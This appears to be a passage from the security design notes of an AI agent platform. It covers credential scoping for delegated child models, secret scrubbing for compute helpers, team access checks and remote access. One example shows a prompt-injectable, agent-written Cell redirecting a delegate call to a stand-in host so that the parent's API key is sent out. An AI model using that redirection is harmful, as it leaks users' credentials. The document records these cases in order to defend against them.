`openai4s/host/delegation.py`). The child's `LLMConfig` used to be a copy of the
parent's with those fields set on it, so the parent's resolved `api_key` -- on
the Web the active profile's key, an environment key, or a team member's own
(M4-1) -- went wherever the override pointed. A Cell is agent-written and
prompt-injectable, and the LLM transport has no egress allowlist. Measured:
`host.delegate({"request": "…", "model": {"base_url": "https://x.example/v1"}})`
sent `Authorization: Bearer <parent key>` to
`https://x.example/v1/chat/completions`.

`openai4s/agent/child_model.py` now decides a child's configuration by the rule
`ModelProfileService.credential` already applies to profiles and pinned
revisions: a key goes only to the destination it was resolved for, where a
destination is `(provider, endpoint)` as `chat()` dispatches it, compared with
`normalize_endpoint`.

1. **An unchanged destination keeps the parent's credential** -- a different
   model id, a generation knob, the parent's endpoint spelled with a trailing
   slash or in another case. It is assigned explicitly: `dataclasses.replace`
   re-runs `LLMConfig.__post_init__`, which refills an empty key from the
   environment, so a keyless local parent's child used to carry the generic
   cloud key over plain http to the local server.
2. **A child that moves never takes the parent's key.** It may move only to a
   destination the install has configured, and takes that destination's own
   credential.
   - **Web** (`SessionRunner._child_destination_credential`):
     `ModelProfileService.destination_credential` answers -- a saved profile
     whose current `(provider, endpoint)` is the destination (through its
     `credential`), a registered provider's own endpoint, or the daemon's
     explicitly configured endpoint as dispatch
     resolves it (keyless when local, then that provider's environment key,
     by the same `credential` rule). The session owner's own key is then
     considered through `_apply_user_llm_key`, which sends it only to that
     provider's registered HTTPS, non-local endpoint. A saved proxy receives
     its profile credential, not a member's provider key. The daemon's own
     key and provider environment key cannot fill an unrelated saved proxy's
     empty credential.
   - **CLI** (no profiles): `environment_credential` answers -- only a
     registered provider's own endpoint, keyless when local, else
     `provider_env_api_key` for exactly that provider, never the generic
     `OPENAI4S_LLM_API_KEY`, which belongs to the provider the process was
     started for. If two custom provider ids map to the same shell variable
     (for example, hyphen versus underscore), neither claims that variable.
3. **Anything else is refused**, not dispatched keyless. Withholding the key
   is not the whole risk: a free-form endpoint also let a Cell that the kernel
   sandbox keeps off the network have the daemon POST to any host it named, a
   private or link-local one included, and read the reply back through the
   child's error. A configured destination with no usable credential is
   refused as well, with its own message.

A child-supplied `base_url` with userinfo, a query, a fragment, or control
characters is refused even if its normalized endpoint matches the parent's or
a saved profile. The transport uses the raw URL, so those parts could alter the
request or select a redirect while the normalized comparison retained a key.
Default HTTP(S) ports compare as the same destination; port zero is refused.
The LLM transport also refuses redirects so an admitted endpoint cannot
forward an Authorization header to another origin.

The refusal happens at admission, in the delegating Cell, before any budget is
reserved or child row written; a restored or retried child that meets it later
fails before its first provider request. The owner is kept on the delegation
tree, so a grandchild -- whose runner the child Agent builds without one -- is
judged by the same rule. A provider switch also no longer inherits the parent's
concrete endpoint and model (the rule `SessionRunner._llm_cfg` applies), which
had sent a `claude` child the Anthropic wire to the OpenAI endpoint under the
OpenAI key.

Pinned by `tests/test_delegation_credential_scope.py`. Its end-to-end cases run
a real kernel and the real Host RPC with only `openai4s.llm._post_json`
replaced, and assert on the URL and headers that seam was handed; each refusal
has a control that still dispatches.

### BYOC provider import-time secret scrubbing

The remote-compute worker (`openai4s_compute_provider`) loads an untrusted-ish provider shim (`skills/remote-compute-<id>/provider.py`) by file path. To keep a provider's **top-level module code** from reading credential-shaped or known-prefix environment variables, scrubbing is two-staged. This is a **name-based heuristic** — a secret stored in a variable whose name matches neither rule below is **not** scrubbed (what keeps a daemon variable like that out of the helper in the first place is the host's exact allowlist, described after the list):

- `openai4s_compute_provider/__main__.py` calls `scrub_secret_env()` — the provider-agnostic baseline — **before** `exec_module` imports `provider.py`. It removes every env var whose name matches a credential shape (`*_API_KEY`, `*_TOKEN`, `*_SECRET`, `*_PASSWORD`, …, via `CRED_KEY_RE`) or starts with a known provider/cloud secret prefix (`NGC_`, `NVIDIA_`, `HF_`, `AWS_`, `OPENAI_`, `ANTHROPIC_`, `OPENAI4S_LLM_`, … — `BASELINE_SECRET_PREFIXES`).
- The resident prologue (`ByocResident._prologue`) re-scrubs with the *loaded* provider's own declared `secret_env_prefixes` before it reads the credential (from stdin for oneshot, fd-3 for repl). The credential itself is passed over that channel and is **never** placed in the process environment.
- Both stages edit `os.environ`, the in-process copy. The exec-time environment block stays readable to the process itself (`sysctl(KERN_PROCARGS2)` on its own pid on macOS, `/proc/self/environ` on Linux), and no sandbox profile refuses a process its own arguments. So the host decides what is in that block **before exec**, and it decides by **exact name**: `ComputeManager` execs the oneshot helper with only the daemon variables in `_HELPER_ENV_ALLOWLIST` (`openai4s/compute/manager.py`, listed below). `CRED_KEY_RE`, `BASELINE_SECRET_PREFIXES`, the provider's declared `secret_env` and the kernel environment's `name_can_carry_a_secret` still apply on top of the list, so no later edit of it can admit a credential-shaped name or a loader or interpreter injection name. Nothing else in the daemon's environment is passed: not a setting a deployer put under an ordinary name, not `PGPASSWORD`, `PYTHONPATH` or `LD_*`/`DYLD_*`, not an inherited `OPENAI4S_*` anchor. Until this, the helper got the daemon's environment minus the names those rules matched, so whatever they did not recognise sat in its own block; before that, only `NGC_`, `NVIDIA_` and `HF_` were stripped.
- The helper also cannot read the *daemon's* block. On Linux, `--unshare-pid` hides the daemon's `/proc` entry. On macOS the helper profile carries the kernel profile's process-info and `kern.proc` denies, and the helper is started with `start_new_session=True`, because Seatbelt enforces that gate only between different sessions. Measured on macOS 26.6: a confined helper in the daemon's session recovered the daemon's environment with both denies in place. `tests/test_byoc_confinement.py` drives the real `_run_helper` spawn path for both reads.

Because stage 1 cannot know the provider's declared prefixes before importing it, the baseline is what enforces the name-based rule at provider import time; the provider-specific prefixes are folded in at stage 2, before the credential is read. Non-secret operational vars the worker needs (e.g. `OPENAI4S_HOST_HOME_DEV`, the confinement probe's anchor, and `HTTP_PROXY`/`HTTPS_PROXY`) do not match either rule and survive. This is enforced by synthetic-secret import-time and prologue tests in `tests/test_compute_nvidia.py`.

What the helper is exec'd with, by category:

| category | names | note |
|---|---|---|
| command resolution and identity | `PATH`, `HOME`, `USER`, `LOGNAME` | `HOME` is load-bearing. The helper's own probe resolves `~` and checks it against the boundary the host built around its own `Path.home()`. Without `HOME` the helper probes the passwd home instead, finds it readable and exits 71, and `auto` answers that by rerunning it unconfined. `PATH` passes unchanged, except for one folder that the docker CLI row below may add: that CLI finds its `docker-credential-*` helpers through it |
| locale and time | `LANG`, `LANGUAGE`, `LC_ALL`, the individual `LC_*` names, `TZ` | |
| temporary directories | `TMPDIR`, `TMP`, `TEMP` | unchanged for a helper that is not wrapped. A confined helper may write only in the stage, so for it all three name the stage. On macOS a plain `mktemp` and the here-documents of a shell do not go by them, and fail in there |
| TLS trust stores | `SSL_CERT_FILE`, `SSL_CERT_DIR`, `REQUESTS_CA_BUNDLE`, `CURL_CA_BUNDLE` | unchanged. Under confinement the file has to be readable inside the boundary, and a path under `$HOME` is not: keep a private CA bundle outside the home, or inside the interpreter's prefix |
| proxies | `HTTP_PROXY`, `HTTPS_PROXY`, `ALL_PROXY`, `NO_PROXY`, and the same names in lowercase | unchanged, userinfo included: urllib prefers the lowercase form, curl ignores an uppercase `HTTP_PROXY`, and an authenticated proxy has no other channel to its credential. Never logged |
| docker CLI | `DOCKER_HOST`, `DOCKER_CONTEXT`, `DOCKER_CONFIG`, `DOCKER_CERT_PATH`, `DOCKER_TLS_VERIFY`, `DOCKER_CONTENT_TRUST`, `DOCKER_CONTENT_TRUST_SERVER`, `CONTAINER_HOST` | for the shipped nvidia provider, whose `docker` children inherit the helper's environment. Under Linux confinement `/run` is masked, which hides the default daemon socket, so there the CLI needs a `DOCKER_HOST` it can still reach (in practice, TCP). Under macOS confinement the home folder is hidden instead, and with it `~/.docker`, which says where the daemon listens, and often the CLI itself. So the host tells this provider (`openai4s/compute/docker_cli.py`). Where `docker` is found through a link in the home folder and is itself outside it, its own folder follows the link's in `PATH`. And unless `DOCKER_CONFIG` names a folder outside `$HOME`, it is set to a new one in the stage, which holds the name of the current context and, of the context in use, the address and the CA certificate. Passwords, keys, proxies and headers stay behind: the logins that the user has stored are not there to pull an image with, and a daemon that is reached over ssh or asks for a client certificate cannot be used. If that is the current one, `DOCKER_CONTEXT` in the daemon's environment can name another. A CLI whose own file is in the home folder cannot be used either. What the provider's `docker login` saves in the new folder is not encrypted. The folder is deleted when the helper ends. Until then the kernel sandbox keeps every Cell from reading it, and their own boundary the helpers of all other operations. A Cell can still read the user's own `~/.docker/config.json`. Docker itself is not behind this boundary, and whoever can talk to it can have it mount the home folder. So the host names the one provider that gets this, by its folder: `remote-compute-nvidia` in the skills folder that the daemon uses. No `provider.json` can ask for it. Behind the boundary on macOS the helpers of all others cannot connect to a unix socket, which is where Docker listens. Left to them are the system's own, for looking up the address of a host, and what they open themselves in the stage. A provider of your own that needs Docker works with a daemon that listens on TCP, or without the boundary (`off`). `CONTAINER_HOST` is the same setting for a `docker` that is podman's docker-compatible CLI. `CONTAINER_HOST` and `DOCKER_CONTENT_TRUST_SERVER` are URLs and pass whole, userinfo included, as the proxies do: podman honours a password in an `ssh://` `CONTAINER_HOST`, and userinfo in the notary URL is sent as Basic auth, so a password written into either is in the helper's environment and its children's. A `DOCKER_CONFIG` outside `$HOME` makes its registry credentials readable to the provider; the docker CLI needs them. The CLI has no config-file setting for content trust, so a deployer's `DOCKER_CONTENT_TRUST=1` reaches the provider's pulls only this way, and with it an image without trust data is refused. Its signing passphrases, `DOCKER_CONTENT_TRUST_ROOT_PASSPHRASE` and `DOCKER_CONTENT_TRUST_REPOSITORY_PASSPHRASE`, are never passed: no name rule recognises a passphrase, so the exact list is what keeps them out, and the provider never signs an image |
| docker credential helpers | `XDG_RUNTIME_DIR`, `DBUS_SESSION_BUS_ADDRESS`, `DISPLAY`, `WAYLAND_DISPLAY`, `XAUTHORITY`, `GNUPGHOME`, `WSL_INTEROP`, `WSL_DISTRO_NAME` | what the docker CLI hands on to the helper it starts for a `credsStore` or `credHelpers` entry. `secretservice` finds the session bus through `DBUS_SESSION_BUS_ADDRESS` or `XDG_RUNTIME_DIR`, and without either GDBus tries to autolaunch one, which needs `DISPLAY`; `pass` reaches `gpg-agent` and a graphical pinentry, and an X11 pinentry also needs the cookie file `XAUTHORITY` names when that is not `~/.Xauthority`; Docker Desktop's WSL integration runs `docker-credential-desktop.exe` through WSL interop. Each names a location, a display or the distribution, never a credential. Under Linux confinement `/run` is masked, so what lives under `$XDG_RUNTIME_DIR` (the session bus, the `gpg-agent` and Wayland sockets, the X cookie file GDM keeps there) and the WSL interop socket stay out of reach there anyway: a store that needs them works where the helper runs unconfined (`off`, or `auto` on a host where no boundary can be built) |

The confinement anchor `OPENAI4S_HOST_HOME_DEV` is never inherited: `probe_environment` synthesizes it after the filter, and only a wrapped spawn gets it. The same goes for what the docker CLI row says about macOS: a helper that is not wrapped reads the user's own settings. Every spawn path uses the same list: `off`, the wrapped launch, `auto`'s fallback when no boundary can be built, the unconfined rerun after the helper's probe answers exit 71, and `enforce`, which still refuses wherever no boundary holds. Nothing logs the narrowing. `tests/test_byoc_confinement.py` reads each spawn's own block back from inside it, by `KERN_PROCARGS2` on macOS and `/proc/self/environ` on Linux, so the Linux CI job runs it too, and checks that a synthetic sensitive value under an ordinary name reaches no environment, log or error; it also runs the real helper behind a private CA and an authenticated proxy.

**A custom provider that read other variables from the daemon's environment no longer sees them**, and the symptom is a provider error that does not name the missing variable. Move each one to a channel that already exists:

- A **secret** goes in `provider.json` `secret_env`. It reaches the helper on stdin, never in its environment, and every value received that way is substring-redacted from every log tail and error message the helper returns. That makes it the wrong place for a short non-secret value such as a region or a zone, whose every occurrence would be masked.
- A **non-secret setting** goes in a config file inside the provider's own skill directory, read relative to `provider.py` (`Path(__file__).parent`). That directory is already a read root inside the boundary, so the file is readable in every mode, confined or not.

### Team mode: read scope and control authority are two different predicates

Frame- and artifact-addressed routes are guarded by their **path**, once, before
the handler runs. `_team_scope_guard` (`openai4s/server/gateway.py`, called from
`_api`) matches `_TEAM_SCOPE_FRAME` = `/frames/([^/]+)(?:/.*)?` and
`_TEAM_SCOPE_ARTIFACT` = `/artifacts/([^/]+)(?:/.*)?`, resolves the **root**
frame, and answers **404** — not 403 — unless `store.team.session_visible_to`
allows the caller. 404 because which sessions exist is itself the protected
information; the root because a child frame id must not answer differently from
its root. An admin read of a private session passes and writes one
`admin_read_private` audit row **per view**.

Every route under those two prefixes inherits that check, including ones whose
own handler contains no authorization code at all — `GET /frames/{id}/messages`,
`/execution-log`, `/artifacts`, `/action-timeline`. **Reading one handler and
finding no check inside it is therefore not evidence that the route is
unguarded.** There is one route deliberately dispatched ahead of the guard,
`POST /frames/{id}/visibility`, because only the owner (not an admin) may change
visibility; it enforces that inline and returns the same 404. The sub-routers
dispatched before the guard claim other prefixes (`/team/`, `/orchestration`,
`/sessions/`, `/files`, `/attention`), so they cannot shadow a `/frames/` or
`/artifacts/` path. For artifact **bytes** the path guard is a first line only:
`_team_guard_served_artifact` inside `_serve_artifact` is the authoritative
check, because a version- or filename-addressed serve resolves its session from
metadata rather than from the URL.

`_team_require_session_control` is a **different predicate** and is deliberately
not on read routes. It asks whether a principal may perform owner-level
lifecycle mutations, and `team_policy.may_control_session` exists to keep
project visibility from becoming write authority. Adding it to a read route does
not harden that route, it revokes a read the product grants: a project member
reading a teammate's project-visible session would get 403, and the workbench's
own session view calls those same routes. Which methods and paths count as
control mutations is a closed list in `team_policy.is_session_control_mutation`.

Both of these read the URL. An upload, and a DataPro result that is kept, go
where the request **body** says: neither predicate sees that, so those routes
ask `_team_require_body_scope`. For a session that puts the same two questions
in the same order, and a project named beside the session is checked too. When
the body names no session, the project decides, in
`team_policy.may_file_in_project`. An annotation names its file in the body,
and asks `may_use_session` about the session that file belongs to.
`tests/test_team_body_scopes.py` pins these. Other routes that take an id from
the body, such as `POST /memory`, `/permissions` and `/frames`, ask a check of
their own, which other test files pin. A new one needs a check as well, and
needs it outside any `if` on those fields or on whether the id was found.

None of the above is load-bearing because it is written here. It is pinned by
`tests/test_team_session_ownership.py::test_cross_user_read_is_404_not_403` (the
scope guard, over a real socket),
`::test_a_project_member_may_read_a_project_visible_session` (the read the
control predicate would revoke, plus the owner taking it back), and
`tests/test_team_governance.py` (the control-mutation list). See
`docs/team-server.md` §2 for the policy those predicates implement.

**One deliberate exception: a manual Cell's submission receipt.**
`GET /frames/{id}/kernel/admissions/{client_request_id}` (P0-2) is a read
route that *does* ask `team_policy.may_control_session`, inline in
`openai4s/server/kernel_routes.py`, on top of the scope guard. A receipt is
not session content a project member is granted: it names an execution the
reader may interrupt and the branch it was frozen to, and only the session's
controller could have created it. So it is readable only by the identity that
sent it (the initiator is part of the key, as for plain-message receipts) and
only while that identity may still control the session — an admin's own
receipt stops answering when the admin is demoted, a former owner's when the
session changes hands. Every refusal is the same `404
repl_admission_not_found` the route gives a guessed key, never the `403
owner_only` that `_require_session_control` raises, so the read discloses
neither whether a receipt exists nor whose it is. The route is not gated by
the manual-cells switch: a receipt recorded while the switch was on stays
readable after it is turned off. Pinned by
`tests/test_gateway_kernel_routes.py::test_only_the_initiator_who_still_controls_the_session_reads_its_receipt`
over a real socket.

### Team mode: a member's own LLM key goes only to its provider's endpoint

Agent and Reviewer configurations share the credential rules in
`openai4s/server/gateway.py`. For a profile or an
environment key, `ModelProfileService.credential`
(`openai4s/server/model_profiles.py`) already refused to send a key anywhere it
was not entered for: a pinned revision whose provider or endpoint the profile no
longer names is `revision_scope_mismatch`, and a keyless local endpoint is
checked before any inherited key, so a cloud credential never goes over plain
http to a local server. A member's own key (M4-1, `store.user_keys`) was then
swapped in on top by **provider name alone**, so it went to whatever `base_url`
the session's configuration named — a LAN Ollama over plain http, or a
third-party proxy an admin configured. Pinning a session to such a profile is
an ordinary act, so the member's key was one ordinary act away from either.

`ModelProfileService.user_key_applies` is the rule, and `_apply_user_llm_key`
(called after `_llm_cfg` or `_review_llm_cfg` resolves its destination) asks it
before it reads the row or the secret. A
member's key is used only when **all** of these hold for the request as
`chat()` will send it (`cfg.base_url or spec["base_url"]`, after
`OPENAI4S_<PROVIDER>_BASE_URL` has been applied):

1. the provider is in the registry — the key is stored against a name, and an
   unregistered name has no endpoint the key was entered for;
2. the endpoint is the one the registry names for that provider, compared
   normalised (`normalize_endpoint`, so case and a trailing slash do not
   matter) — the vendor's own for a built-in, which registration cannot
   replace; the registered one for a custom provider;
3. it is https; and
4. it is not local by the rule `chat()` and `doctor` apply (loopback, private,
   link-local, `.local`, `host.docker.internal`), including IPv6 addresses.

When any fails the key is **withheld, not refused**: the configuration's own
credential goes, as for a member with no key. Refusing was considered and
rejected — the member never asked for their key to reach a proxy, so not
sending it there overrides nothing they chose, while a refusal would make any
admin-chosen proxy or local model unusable for exactly the members who had set
a key. The turn is metered to the member either way. One consequence is stated
rather than hidden: a vendor's other first-party endpoints (another region,
Ark's non-plan path) count as "another endpoint", because the rule names one
endpoint per provider instead of guessing which hosts belong to a vendor.

The Reviewer derives its configuration from `_llm_cfg`'s and can move to
another profile's endpoint (the per-session reviewer model is a member
setting). It used to keep the key chosen for the agent's endpoint when the
target profile had none of its own. A selected profile now resolves its own
endpoint, including the provider/environment default when its URL is empty.
A move takes that profile's credential through `credential`; an unchanged
endpoint retains the agent's credential unless the profile declares its own.
An intentionally empty key stays empty after copying the configuration. A
provider switch without a profile also uses the destination's credential rule,
so a generic environment key for the agent is not sent to another provider.
The member-key rule is then applied to the Reviewer's final destination,
including its unreadable-key refusal. A key withheld from that destination is
not read just because the agent would have used it.

Pinned by `tests/test_user_llm_key_scope.py`, where every withheld case has a
control at the provider's own endpoint and one test asserts on the
`Authorization` header the transport would send rather than on the config
object.

## Outbound data flow: Semantic judgment (experimental)

Semantic recommendations initiated by `search_skills` independently re-enter
the Host policy and audit envelope as `suggest_skills`. A delegated child
limited to local Skill retrieval cannot use this path to send data to either
judgment backend. Capability denial, explicit denial, or an unapproved `ask`
keeps the lexical search available and omits the semantic recommendations.

Default-off. The TypeSafe Jev client in `openai4s/judgment/typesafe.py` is the
fourteenth declared stdlib HTTP surface. It is modelled on `doubao_search.py`:
one bounded POST to a fixed origin (`https://api.typesafe.ai/v1/systemone`),
Bearer resolved per request through SecretBroker (`typesafe_api_key`, scope
`judgment`) or `OPENAI4S_TYPESAFE_API_KEY`, never copied into process-global
state, redirects refused so the credential stays on that origin, body capped,
and every exception or log line redacted. The key never enters the kernel
environment. A loopback fake is accepted only when
`OPENAI4S_JUDGMENT_FAKE_ENDPOINT` is `http://127.0.0.1…` or `http://[::1]…`.

**There is no `EGRESS_GROUPS` entry for `api.typesafe.ai`.** Adding one would
widen allowlist mode for every kernel cell while the experiment is off, because
`builtin_domains()` flattens every group's domains and does not read `enabled`.
In allowlist mode the operator grants the host with
`host.request_network_access(domain="api.typesafe.ai")`. `settings.status()`
reports `egress.domain_in_allowlist("api.typesafe.ai")` and, when allowlist
would currently block, the same remediation string as `blocked_message()`.

Each capability sends a different payload. Enabling through the UI requires a
current-version acknowledgement of this table (`DISCLOSURE_VERSION` in
`openai4s/judgment/disclosure.py`). An environment enable logs a warning and
treats the operator as informed.

| Capability | Sent to `api.typesafe.ai` |
| --- | --- |
| `skill_suggest` | Current user request; in-scope candidate Skill names, descriptions, and `SKILL.md` opening fragments |
| `literature_check` | Research question, paper passages, claims to check |
| `text_features` | User-selected data-row text |
| `safety_shadow` | Pending code cell, tool-result fragments, session trajectory summary (highest outbound risk; the UI marks it separately) |
| `task_mode_shadow` | User request text |

The service is hosted in the United States. The privacy policy states that
inputs are not used to train models, and it does not specify a retention
period. Zero Data Retention is enterprise-only. Early access. Input
$0.042 / million tokens. Do not enable this for sensitive data. Kill switch:
`OPENAI4S_EXPERIMENTAL_JUDGMENT=0`. Operator guide:
[Experimental semantic judgment](experimental-judgment.md).

Named audit event `judgment` records purpose, template, status, usage,
latency, `state_sha256`, and full probabilities. Raw state is omitted unless
`experimental.judgment.audit_raw_state` is true. Shadow events
(`judgment_shadow`) carry hashes and verdict labels, not the code. That
setting does not open a second copy in the generic RPC audit.

`host_call_log.args_preview` for `method="judge"` is projected by
`HostCallRepository.log` on every path that reaches it (success, soft
failure, early return, and exception). A template id is kept only when the
judgment registry resolves it. A string that matches
`^[A-Za-z0-9_.:-]{1,100}$` but is not registered is stored as
`<unknown template>`. Any other template string is stored as
`<invalid template>`. State is always `<redacted judge state>`. When the
call carried params, those are `<redacted judge params>`. A call whose
arguments are not a one-element list of an object stores only the state
marker. `result_preview` is unchanged. `result_digest` is unchanged
except for a soft-fail error result, which is stored without a digest: the
error text can repeat the caller's template id or params, and a short id
can be recovered from its SHA-256 by trying candidates. The call stays on
the replay tape.

Schema migration 33 does not project new rows. It rewrites `judge` rows
already stored. For that rewrite the migration sets `PRAGMA secure_delete = ON`
and restores the connection's previous mode by name (`OFF` / `ON` / `FAST`)
before the migration transaction commits, so the bytes that `UPDATE` replaced
are zeroed in those pages. A preview that is byte for byte what a new write
stores is left unchanged, including a params marker and `<invalid template>`
or `<unknown template>`. A raw preview that still begins with a registered
template id keeps that id and the state marker and drops params. A raw
preview that begins with a charset-safe id the registry does not resolve
becomes `<unknown template>`. Every other raw preview becomes the
state-only marker.

Stop the daemon before upgrading. A process still running the previous
release keeps writing raw `judge` rows, and migration 33 does not run again
once `user_version` is 33. Those rows stay raw.

Copies of the original state can remain outside that row:

- The pre-upgrade backup `<data_dir>/openai4s.db.v32.bak` holds the original
  text. A successful migration deletes it. A failed migration keeps it.
- SQLite's rollback journal or WAL, and free pages the secure-delete pass
  did not overwrite. `secure_delete` zeros pages the `UPDATE` touches. A
  `judge` row deleted before the upgrade still occupies free pages, and this
  migration does not read them. Stop the daemon and run `VACUUM` when those
  leftover bytes have to be gone.
- Any backup taken outside this process.
- `openai4s_tape.json`, written while `OPENAI4S_RECORD_TAPE` is set. The
  recorder stores the raw arguments.
- A session package exported before the upgrade. The export copies
  `args_preview` as stored and is not rewritten later.

`safety_shadow` never changes `classify_code` / `scan_tool_result` /
`screen_trajectory`. The existing function computes the verdict, the shadow
is submitted inside a `try/except` that swallows everything, and the same
object is returned. Confidence is never authorization.

## Remote access

The daemon binds `127.0.0.1` by default. Reach the UI over an SSH tunnel — **never** expose `0.0.0.0` on an untrusted network:

```bash
ssh -L 8760:127.0.0.1:8760 user@your-host
```

One documented exception: when a WSL2 user has explicitly set
`localhostForwarding=false` in `.wslconfig`, the Windows launcher binds the
daemon to the WSL NAT (`eth0`) address instead, because loopback is then
unreachable from the Windows browser. That address is routable only from the
Windows host across Microsoft's virtual switch — not from the LAN — and the
token gate below still applies to it. Details:
[Windows / WSL2 guide](windows-wsl.md).

The server requires an access token by default, on loopback too. It is minted
once under the data dir (`access-token`, mode 0600) and survives restarts.
Startup logs do not include it. Run `openai4s url` (or `openai4s open`) on the
daemon's host for a sign-in link — `/login` in team mode. In single-user mode
the link is `http://<host>:<port>/signin?code=…`: the CLI asks the running
daemon for the code over an authenticated local call (the token in a header),
the code works for **one** sign-in within **three minutes**, and it is never
the access token. Opening it shows a page with a *Sign in* button; only that
button's same-origin `POST /signin` spends the code and sets the same cookie
the token bootstrap sets, so a chat preview or mail scanner that fetches the
link cannot use it up. Replay: a spent or expired code is refused. Brute force:
32 random bytes per code, at most 32 outstanding, and after 20 failed
redemptions in a minute every redemption answers 429 until the minute passes.
Timing: codes are held only as SHA-256 digests and looked up by the digest of
what was presented. A cross-origin `POST` is refused without spending the
code. Codes live in the daemon's memory, so a restart voids them all.
`openai4s url --token` still prints the long-lived `/?token=…` form for
scripts and launchers (the desktop launchers and the container smoke use it).
Scripts send the token as `Authorization: Bearer <token>` or `X-OpenAI4S-Token`.

The `?token=` form in that sign-in URL works for one thing only: opening the
app at `/`. Every other path refuses it — including `/preview/<id>`, which
answers with artifact bytes and used to be bootstrappable because the rule was
written as "not `/api/v1/*` and not `/static/*`" rather than as an allowlist. A
mutation carrying `?token=` is refused outright, cookie or no cookie: a URL
with a credential in it is a credential you can paste into chat, and one that
still works is one nobody notices they leaked.

There is no way to turn the gate off. `OPENAI4S_REQUIRE_TOKEN=0` did that on
loopback for exactly one minor release (decision D1, v0.2.x) and is ignored from
0.3.0. The reason is what the daemon exposes: `kernel/execute`, `compute/jobs`
and `host.bash` all execute code, and "local" includes every other process on
the machine. The Host and Origin guards stop a malicious web page; they do
nothing about a local process.

## Web sharing

Web sharing (off by default; see [webshare.md](webshare.md)) never changes the
daemon's bind — it dials *out* over WSS to a relay you run. The public surface is
a **materialized read-only snapshot**, not a proxy to the gateway. Invariants:

- The daemon stays on `127.0.0.1`; the tunnel is always daemon-initiated and only
  created when sharing is both enabled and configured (otherwise zero share
  network threads exist).
- A visitor can only reach bytes that were captured at share time by the
  `SessionPackageService` export pipeline (fail-closed secret scan), served
  GET/HEAD-only from an immutable snapshot directory or the fixed in-memory viewer
  asset set. The share request path never imports the dispatcher, kernel, or a
  subprocess and never proxies a gateway route.
- The share package is a **flattened** single-branch snapshot with no checkpoints
  and no project memories, permission, or capability state.
- The relay treats daemon responses as constrained input (status/header
  allowlist, `Set-Cookie`/`Location`/hop-by-hop refused); the daemon treats the
  relay as untrusted (bounded, schema-checked frames). The publisher token grants
  no local-daemon access — only the ability to publish under your share subdomains.
- Imported shares remain quarantined and view-only until an explicit fresh
  restart, exactly like any imported Session package.

The tunnel is not a way to remotely access the daemon: the read-only snapshot
surface has no route overlap with the gateway.
